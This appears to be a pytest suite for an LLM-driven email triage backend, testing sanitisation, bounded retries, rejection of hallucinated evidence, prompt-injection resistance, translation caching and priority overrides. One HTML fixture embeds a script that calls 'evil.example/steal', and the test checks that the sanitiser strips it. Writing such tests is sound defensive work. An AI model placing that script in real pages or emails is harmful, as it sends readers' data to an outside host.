from __future__ import annotations

from datetime import UTC, date, datetime
from pathlib import Path

import pytest
from alembic import command
from alembic.config import Config
from fastapi.testclient import TestClient
from sqlalchemy import func, select
from sqlalchemy.engine import Engine
from sqlalchemy.orm import Session

BACKEND_ROOT = Path(__file__).resolve().parents[1]


def _upgrade_db(db_url: str) -> None:
    cfg = Config(str(BACKEND_ROOT / "alembic.ini"))
    cfg.set_main_option("script_location", str(BACKEND_ROOT / "alembic"))
    cfg.set_main_option("sqlalchemy.url", db_url)
    command.upgrade(cfg, "head")


def _authed_client(app) -> tuple[TestClient, dict[str, str]]:
    from app.config import get_settings
    from app.security import SESSION_COOKIE_NAME, issue_session_cookie_and_csrf

    settings = get_settings()
    cookie_val, csrf = issue_session_cookie_and_csrf("local-owner", settings.session_secret_key)
    client = TestClient(app)
    client.cookies.set(SESSION_COOKIE_NAME, cookie_val)
    return client, {"X-CSRF-Token": csrf}


def test_t04_html_multipart_truncation_and_empty_normalization() -> None:
    from app.gmail.parser import normalize_email_content

    dirty_html = (
        "<html><head><style>body{color:red}</style>"
        "<script>fetch('https://evil.example/steal')</script></head>"
        "<body><h1>Thông báo học vụ</h1><p>Nộp bài trước 2026-12-20.</p>"
        "<img src='https://tracker.example/pixel.gif' /></body></html>"
    )
    res = normalize_email_content(plain_text=None, html_text=dirty_html)
    assert not res.is_empty
    assert "fetch(" not in res.text
    assert "pixel.gif" not in res.text
    assert "Thông báo học vụ" in res.text
    assert "Nộp bài trước 2026-12-20." in res.text
    assert not res.truncated

    huge = "A" * 13_500
    trunc_res = normalize_email_content(plain_text=huge, html_text=None, max_chars=12_000)
    assert trunc_res.truncated is True
    assert len(trunc_res.text) == 12_000

    empty_res = normalize_email_content(
        plain_text="   \n\t  ", html_text="<html><body></body></html>"
    )
    assert empty_res.is_empty is True


@pytest.mark.parametrize("agent", ["intelligence", "assistant"])
@pytest.mark.parametrize("error_type", ["schema", "parser"])
@pytest.mark.parametrize("persistent", [False, True])
@pytest.mark.parametrize("transient_first", [False, True])
def test_t08_invalid_output_repair_is_bounded(
    isolated_db_engine: Engine,
    test_db_url: str,
    agent: str,
    error_type: str,
    persistent: bool,
    transient_first: bool,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from langchain_core.exceptions import OutputParserException

    from app.agents.graph import analyze_single_email
    from app.agents.llm import DeterministicLocalRunner, LlmTransientError
    from app.gmail.fixtures import get_synthetic_fixtures
    from app.models import Account, Analysis, Email, Job
    from app.schemas import IntelligenceOutput

    waits = []
    monkeypatch.setattr("app.agents.graph.time.sleep", waits.append)

    _upgrade_db(test_db_url)
    fixture = get_synthetic_fixtures()[0]
    with Session(isolated_db_engine) as db:
        account = Account(
            google_subject="schema-test", email="schema@test.local", status="CONNECTED"
        )
        db.add(account)
        db.flush()
        email = Email(
            account_id=account.id,
            gmail_message_id="fixture-schema",
            sender=fixture.sender,
            subject=fixture.subject,
            received_at=fixture.received_at,
            body_text=fixture.plain_text,
            body_hash="schema-hash",
            status="NEW",
        )
        db.add(email)
        db.flush()
        job = Job(account_id=account.id, email_id=email.id, type="ANALYZE", status="RUNNING")
        db.add(job)
        db.commit()
        email_id, job_id = email.id, job.id

    class InvalidThenValid(DeterministicLocalRunner):
        calls = 0

        def maybe_fail(self, kwargs):
            self.calls += 1
            if transient_first and self.calls <= 2:
                raise LlmTransientError("LLM_RATE_LIMITED", "rate limited", retry_after=7)
            if self.calls > 1 + 2 * int(transient_first):
                assert kwargs["repair_hint"]
            if self.calls == 1 + 2 * int(transient_first) or persistent:
                if error_type == "parser":
                    raise OutputParserException("invalid JSON")
                IntelligenceOutput.model_validate({})

        def run_intelligence(self, **kwargs):
            if agent == "intelligence":
                self.maybe_fail(kwargs)
            return super().run_intelligence(**kwargs)

        def run_assistant(self, **kwargs):
            if agent == "assistant":
                self.maybe_fail(kwargs)
            return super().run_assistant(**kwargs)

    runner = InvalidThenValid()
    outcome = analyze_single_email(
        isolated_db_engine, email_id=email_id, job_id=job_id, runner=runner
    )
    assert runner.calls == (
        2 if transient_first and agent == "assistant" else 3 if transient_first else 2
    )
    assert waits == (
        [7] if transient_first and agent == "assistant" else [7, 7] if transient_first else []
    )
    if persistent or transient_first:
        assert outcome.status == "FAILED"
        assert outcome.error_code == (
            "LLM_RATE_LIMITED" if transient_first and agent == "assistant" else "VALIDATION_FAILED"
        )
        with Session(isolated_db_engine) as db:
            assert (
                db.execute(
                    select(Analysis).where(Analysis.email_id == email_id)
                ).scalar_one_or_none()
                is None
            )
    else:
        assert outcome.status == "PROCESSED"


@pytest.mark.parametrize("wrapped", [False, True])
def test_gemini_retry_after_header_is_preserved(
    monkeypatch: pytest.MonkeyPatch, wrapped: bool
) -> None:
    import httpx
    from google.genai.errors import ClientError

    from app.agents.llm import GeminiLangChainRunner, LlmTransientError
    from app.config import Settings
    from app.schemas import IntelligenceOutput

    response = httpx.Response(429, headers={"Retry-After": "7"})
    error = ClientError(429, {"error": {"message": "rate limit"}}, response)
    runner = GeminiLangChainRunner(Settings())

    def fail():
        if wrapped:
            try:
                raise error
            except ClientError as cause:
                raise RuntimeError("429 rate limited") from cause
        raise error

    monkeypatch.setattr(runner, "_client", fail)
    with pytest.raises(LlmTransientError) as raised:
        runner._run_tool_phase_and_parse(
            system_prompt="", user_prompt="", tools=[], schema=IntelligenceOutput
        )
    assert raised.value.retry_after == 7


def test_retry_after_http_date() -> None:
    from datetime import timedelta
    from email.utils import format_datetime

    import httpx
    from google.genai.errors import ClientError

    from app.agents.llm import _retry_after_seconds

    retry_at = datetime.now(UTC) + timedelta(seconds=60)
    response = httpx.Response(429, headers={"Retry-After": format_datetime(retry_at, usegmt=True)})
    error = ClientError(429, {}, response)
    assert 58 <= _retry_after_seconds(error) <= 60


@pytest.mark.parametrize("headers", [{}, {"Retry-After": "invalid"}])
def test_retry_after_uses_conservative_default(headers: dict[str, str]) -> None:
    import httpx
    from google.genai.errors import ClientError

    from app.agents.llm import _retry_after_seconds

    error = ClientError(429, {}, httpx.Response(429, headers=headers))
    assert _retry_after_seconds(error) == 10.0


@pytest.mark.parametrize("code", [500, 502, 503, 504])
def test_gemini_server_errors_are_retryable(monkeypatch: pytest.MonkeyPatch, code: int) -> None:
    import httpx
    from google.genai.errors import ServerError

    from app.agents.llm import GeminiLangChainRunner, LlmTransientError
    from app.config import Settings
    from app.schemas import IntelligenceOutput

    error = ServerError(
        code,
        {"error": {"message": "unavailable"}},
        httpx.Response(code, headers={"Retry-After": "7"}),
    )
    runner = GeminiLangChainRunner(Settings())

    def fail():
        raise error

    monkeypatch.setattr(runner, "_client", fail)
    with pytest.raises(LlmTransientError) as raised:
        runner._run_tool_phase_and_parse(
            system_prompt="", user_prompt="", tools=[], schema=IntelligenceOutput
        )
    assert raised.value.code == "LLM_UNAVAILABLE"
    assert raised.value.retry_after == 7


@pytest.mark.parametrize("failure", ["schema", "transient", "unavailable"])
@pytest.mark.parametrize("persistent", [False, True])
def test_translation_retries_recoverable_agent_failure(
    isolated_db_engine: Engine,
    test_db_url: str,
    failure: str,
    persistent: bool,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.agents.graph import translate_single_email
    from app.agents.llm import DeterministicLocalRunner, LlmTransientError
    from app.models import Account, AgentRun, Email, Job
    from app.schemas import AssistantOutput

    waits = []
    monkeypatch.setattr("app.agents.graph.time.sleep", waits.append)

    _upgrade_db(test_db_url)
    with Session(isolated_db_engine) as db:
        account = Account(
            google_subject="translate-test", email="translate@test.local", status="CONNECTED"
        )
        db.add(account)
        db.flush()
        email = Email(
            account_id=account.id,
            gmail_message_id="fixture-translate",
            sender="test@example.test",
            subject="Hello",
            received_at=datetime.now(UTC),
            body_text="Test message.",
            body_hash="translate-hash",
            status="NEW",
        )
        db.add(email)
        db.flush()
        job = Job(account_id=account.id, email_id=email.id, type="TRANSLATE", status="RUNNING")
        db.add(job)
        db.commit()
        email_id, job_id = email.id, job.id

    class FlakyRunner(DeterministicLocalRunner):
        calls = 0

        def run_assistant(self, **kwargs):
            self.calls += 1
            if self.calls == 1 or persistent:
                if failure == "schema":
                    AssistantOutput.model_validate({"summary": 7})
                raise LlmTransientError(
                    "LLM_UNAVAILABLE" if failure == "unavailable" else "LLM_RATE_LIMITED",
                    "temporary",
                    retry_after=7,
                )
            if failure == "schema":
                assert kwargs["repair_hint"]
            return super().run_assistant(**kwargs)

    runner = FlakyRunner()
    result, error = translate_single_email(
        isolated_db_engine, email_id=email_id, job_id=job_id, target_language="vi", runner=runner
    )
    if persistent:
        assert (
            error
            == (
                {
                    "schema": "VALIDATION_FAILED",
                    "transient": "LLM_RATE_LIMITED",
                    "unavailable": "LLM_UNAVAILABLE",
                }[failure]
            )
        )
        assert result is None
        assert runner.calls == (2 if failure == "schema" else 3)
    else:
        assert error is None
        assert result
        assert runner.calls == 2
    with Session(isolated_db_engine) as db:
        runs = db.execute(select(AgentRun).where(AgentRun.job_id == job_id)).scalars().all()
        assert len(runs) == runner.calls
        assert sum(run.status == "SUCCEEDED" for run in runs) == (0 if persistent else 1)
    assert waits == ([7] * (runner.calls - 1) if failure != "schema" else [])


def test_t05_t06_t07_t11_ten_fixtures_pipeline_and_traces(
    isolated_db_engine: Engine,
    test_db_url: str,
) -> None:
    _upgrade_db(test_db_url)
    from app.main import create_app
    from app.models import AgentRun, Email, Notification

    app = create_app()
    client, csrf_headers = _authed_client(app)
    with client:
        r_set = client.put(
            "/api/v1/settings",
            headers=csrf_headers,
            json={
                "language": "vi",
                "topics": ["ACADEMIC", "CAREER", "COMPETITION", "TECHNOLOGY"],
                "telegramEnabled": True,
                "dailyLimit": 50,
                "cloudLlmOptIn": False,
            },
        )
        assert r_set.status_code == 200
        assert r_set.json()["telegramEnabled"] is True

        r_sync = client.post(
            "/api/v1/sync",
            headers=csrf_headers,
            json={"source": "fixtures"},
        )
        assert r_sync.status_code == 202
        job_id = r_sync.json()["jobId"]

        r_job = client.get(f"/api/v1/jobs/{job_id}")
        assert r_job.status_code == 200
        assert r_job.json()["status"] == "SUCCEEDED"

        # Rerun sync on same 10 fixtures -> zero duplicate rows
        r_sync_again = client.post(
            "/api/v1/sync",
            headers=csrf_headers,
            json={"source": "fixtures"},
        )
        assert r_sync_again.status_code == 202

        r_list = client.get("/api/v1/emails?size=50")
        assert r_list.status_code == 200
        items = r_list.json()["items"]
        assert r_list.json()["total"] == 10
        assert len(items) == 10

        by_msg_id = {item["gmailMessageId"]: item for item in items}

        # T05: Kaggle competition fixture
        kaggle = by_msg_id["fixture-01-kaggle"]
        kaggle_detail = client.get(f"/api/v1/emails/{kaggle['id']}").json()
        assert kaggle_detail["status"] == "PROCESSED"
        assert kaggle_detail["analysis"]["category"] == "COMPETITION"
        assert len(kaggle_detail["deadlines"]) == 1
        dl = kaggle_detail["deadlines"][0]
        assert dl["date"] == "2027-02-22"
        assert dl["instant"] is None
        assert dl["timezone"] is None
        assert 2 <= len(kaggle_detail["analysis"]["summary"]) <= 5
        run_agents = {run["agentName"]: run for run in kaggle_detail["agentRuns"]}
        assert {"INTELLIGENCE", "ASSISTANT"} == set(run_agents.keys())
        assert any(
            tc["name"] == "get_priority_policy" for tc in run_agents["INTELLIGENCE"]["toolCalls"]
        )
        assert any(
            tc["name"] in {"get_language_preference", "get_analysis_context"}
            for tc in run_agents["ASSISTANT"]["toolCalls"]
        )

        # T06: Urgent academic fixture -> HIGH with evidence & notification outbox
        academic = by_msg_id["fixture-02-urgent-academic"]
        acad_detail = client.get(f"/api/v1/emails/{academic['id']}").json()
        assert acad_detail["analysis"]["effectivePriority"] == "HIGH"
        assert acad_detail["analysis"]["evidence"]

        # T07: Newsletter not HIGH; ambiguous deadline marked needsReview=True
        newsletter = by_msg_id["fixture-05-newsletter"]
        news_detail = client.get(f"/api/v1/emails/{newsletter['id']}").json()
        assert news_detail["analysis"]["effectivePriority"] in {"LOW", "MEDIUM"}

        ambig = by_msg_id["fixture-07-ambiguous-deadline"]
        ambig_detail = client.get(f"/api/v1/emails/{ambig['id']}").json()
        assert any(d["needsReview"] is True for d in ambig_detail["deadlines"])

        # T11: OTP security email -> SKIPPED_SENSITIVE, body not stored, 0 agent runs, 0 alerts
        otp = by_msg_id["fixture-08-otp"]
        otp_detail = client.get(f"/api/v1/emails/{otp['id']}").json()
        assert otp_detail["status"] == "SKIPPED_SENSITIVE"
        assert otp_detail["bodyText"] is None
        assert otp_detail["analysis"] is None
        assert otp_detail["agentRuns"] == []

        # Empty email -> SKIPPED_EMPTY
        empty_item = by_msg_id["fixture-10-empty"]
        assert empty_item["status"] == "SKIPPED_EMPTY"

    with Session(isolated_db_engine) as db:
        otp_row = db.execute(
            select(Email).where(Email.gmail_message_id == "fixture-08-otp")
        ).scalar_one()
        otp_runs = db.execute(
            select(func.count()).select_from(AgentRun).where(AgentRun.email_id == otp_row.id)
        ).scalar_one()
        otp_notifs = db.execute(
            select(func.count())
            .select_from(Notification)
            .where(Notification.email_id == otp_row.id)
        ).scalar_one()
        assert otp_runs == 0
        assert otp_notifs == 0


def test_t08_t09_t14_hallucination_injection_and_bounded_retry(
    isolated_db_engine: Engine,
    test_db_url: str,
) -> None:
    _upgrade_db(test_db_url)
    from app.agents.graph import analyze_single_email
    from app.agents.llm import FaultInjectedAgentRunner, LlmTransientError
    from app.gmail.fixtures import get_synthetic_fixtures
    from app.models import Account, Analysis, Email, Job, Preference
    from app.schemas import ExtractedDeadline, IntelligenceOutput

    kaggle_fix = next(
        f for f in get_synthetic_fixtures() if f.gmail_message_id == "fixture-01-kaggle"
    )
    inj_fix = next(
        f for f in get_synthetic_fixtures() if f.gmail_message_id == "fixture-09-injection"
    )

    with Session(isolated_db_engine) as db:
        acc = Account(google_subject="sub-test-1", email="student@test.local", status="CONNECTED")
        db.add(acc)
        db.flush()
        db.add(Preference(account_id=acc.id, language="vi", topics=["COMPETITION"]))
        email_bad = Email(
            account_id=acc.id,
            gmail_message_id="msg-hallucinated",
            sender=kaggle_fix.sender,
            subject=kaggle_fix.subject,
            received_at=kaggle_fix.received_at,
            body_text=kaggle_fix.plain_text,
            body_hash="hash-hallucinated",
            status="NEW",
        )
        email_inj = Email(
            account_id=acc.id,
            gmail_message_id="msg-injection",
            sender=inj_fix.sender,
            subject=inj_fix.subject,
            received_at=inj_fix.received_at,
            body_text=inj_fix.plain_text,
            body_hash="hash-injection",
            status="NEW",
        )
        email_429 = Email(
            account_id=acc.id,
            gmail_message_id="msg-429",
            sender=kaggle_fix.sender,
            subject=kaggle_fix.subject,
            received_at=kaggle_fix.received_at,
            body_text=kaggle_fix.plain_text,
            body_hash="hash-429",
            status="NEW",
        )
        db.add_all([email_bad, email_inj, email_429])
        db.flush()
        job1 = Job(account_id=acc.id, email_id=email_bad.id, type="ANALYZE", status="RUNNING")
        job2 = Job(account_id=acc.id, email_id=email_inj.id, type="ANALYZE", status="RUNNING")
        job3 = Job(account_id=acc.id, email_id=email_429.id, type="ANALYZE", status="RUNNING")
        db.add_all([job1, job2, job3])
        db.commit()
        email_bad_id, job1_id = email_bad.id, job1.id
        email_inj_id, job2_id = email_inj.id, job2.id
        email_429_id, job3_id = email_429.id, job3.id

    # T08: Hallucinated evidence rejected after 1 repair attempt -> FAILED, no Analysis row
    hallucinating_runner = FaultInjectedAgentRunner(
        intelligence_outputs=[
            IntelligenceOutput(
                category="COMPETITION",
                priority="HIGH",
                requires_action=True,
                reason="Hallucinated",
                deadlines=[
                    ExtractedDeadline(
                        raw_text="2099-01-01",
                        date=date(2099, 1, 1),
                        evidence="THIS STRING DOES NOT EXIST IN EMAIL AT ALL",
                        needs_review=False,
                    )
                ],
                evidence=["COMPLETELY INVENTED EVIDENCE"],
            ),
            IntelligenceOutput(
                category="COMPETITION",
                priority="HIGH",
                requires_action=True,
                reason="Still hallucinating on repair",
                deadlines=[],
                evidence=["STILL NOT IN THE EMAIL BODY"],
            ),
        ]
    )
    outcome_bad = analyze_single_email(
        isolated_db_engine,
        email_id=email_bad_id,
        job_id=job1_id,
        runner=hallucinating_runner,
    )
    assert outcome_bad.status == "FAILED"
    assert outcome_bad.error_code == "VALIDATION_FAILED"
    assert hallucinating_runner.intelligence_calls == 2  # initial + max 1 repair

    with Session(isolated_db_engine) as db:
        assert db.get(Email, email_bad_id).status == "FAILED"
        assert (
            db.execute(
                select(Analysis).where(Analysis.email_id == email_bad_id)
            ).scalar_one_or_none()
            is None
        )

    # T09: Embedded prompt injection -> processed safely, no leaked secrets
    outcome_inj = analyze_single_email(
        isolated_db_engine,
        email_id=email_inj_id,
        job_id=job2_id,
    )
    assert outcome_inj.status == "PROCESSED"
    with Session(isolated_db_engine) as db:
        inj_analysis = db.execute(
            select(Analysis).where(Analysis.email_id == email_inj_id)
        ).scalar_one()
        combined_text = " ".join(
            [
                inj_analysis.reason,
                " ".join(inj_analysis.summary),
                inj_analysis.safe_notification_text or "",
            ]
        )
        assert "test-internal-service-token" not in combined_text
        assert "test-session-secret-key" not in combined_text

    # T14: Transient 429 error -> bounded retry <= 3 total attempts
    rate_limited_runner = FaultInjectedAgentRunner(
        transient_error=LlmTransientError(
            "LLM_RATE_LIMITED", "429 Too Many Requests", retry_after=0.01
        )
    )
    outcome_429 = analyze_single_email(
        isolated_db_engine,
        email_id=email_429_id,
        job_id=job3_id,
        runner=rate_limited_runner,
        max_attempts=3,
    )
    assert outcome_429.status == "FAILED"
    assert outcome_429.error_code == "LLM_RATE_LIMITED"
    assert rate_limited_runner.intelligence_calls == 3


def test_t10_t15_translation_cache_and_priority_override(
    isolated_db_engine: Engine,
    test_db_url: str,
) -> None:
    _upgrade_db(test_db_url)
    from app.main import create_app

    app = create_app()
    client, csrf_headers = _authed_client(app)
    with client:
        client.post("/api/v1/sync", headers=csrf_headers, json={"source": "fixtures"})
        items = client.get("/api/v1/emails?size=50").json()["items"]
        kaggle_id = next(i["id"] for i in items if i["gmailMessageId"] == "fixture-01-kaggle")

        before_detail = client.get(f"/api/v1/emails/{kaggle_id}").json()
        initial_runs = len(before_detail["agentRuns"])
        assert initial_runs == 2

        # T10: First translation call runs Agent 2 TRANSLATE; second call hits body_hash cache
        t1 = client.post(
            f"/api/v1/emails/{kaggle_id}/translations",
            headers=csrf_headers,
            json={"language": "vi"},
        )
        assert t1.status_code in {200, 202}
        detail_after_t1 = client.get(f"/api/v1/emails/{kaggle_id}").json()
        assert any(tr["language"] == "vi" for tr in detail_after_t1["translations"])
        runs_after_t1 = len(detail_after_t1["agentRuns"])
        assert runs_after_t1 == initial_runs + 1  # ONLY Agent 2 ran, Agent 1 NOT rerun!

        t2 = client.post(
            f"/api/v1/emails/{kaggle_id}/translations",
            headers=csrf_headers,
            json={"language": "vi"},
        )
        assert t2.status_code == 200
        assert t2.json()["cached"] is True
        detail_after_t2 = client.get(f"/api/v1/emails/{kaggle_id}").json()
        assert len(detail_after_t2["agentRuns"]) == runs_after_t1

        # T15: User overrides priority to HIGH, then triggers reanalysis -> override retained
        p_resp = client.patch(
            f"/api/v1/emails/{kaggle_id}/priority",
            headers=csrf_headers,
            json={"priority": "HIGH"},
        )
        assert p_resp.status_code == 200
        assert p_resp.json()["effectivePriority"] == "HIGH"

        re_resp = client.post(f"/api/v1/emails/{kaggle_id}/analyze", headers=csrf_headers)
        assert re_resp.status_code == 202

        after_re = client.get(f"/api/v1/emails/{kaggle_id}").json()
        assert after_re["analysis"]["userPriority"] == "HIGH"
        assert after_re["analysis"]["effectivePriority"] == "HIGH"
